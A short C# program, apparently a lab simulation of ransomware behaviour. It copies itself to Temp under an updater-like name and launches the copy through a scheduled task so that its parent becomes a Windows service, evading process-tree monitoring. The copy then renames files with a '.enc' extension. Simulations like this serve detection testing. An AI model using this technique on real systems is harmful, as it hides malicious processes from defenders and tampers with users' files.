// Escapes the process tree: copies itself to Temp and has the Task Scheduler run the copy,
// whose parent is then a Windows service. The copy renames the files.
using System;
using System.IO;
using System.Reflection;
static class Program
{
    static void Main(string[] args)
    {
        Lab.Check();
        if (args.Length > 0) { Lab.RenameAll(".enc"); return; }
        string copy = Path.Combine(Path.GetTempPath(), "lab_updater.exe");
        File.Copy(Assembly.GetExecutingAssembly().Location, copy, true);
        Lab.Run("schtasks.exe", "/create /f /tn LabUpdater /sc once /st 23:59 /tr \"\\\"" + copy + "\\\" child\"");
        Lab.Run("schtasks.exe", "/run /tn LabUpdater");
    }
}
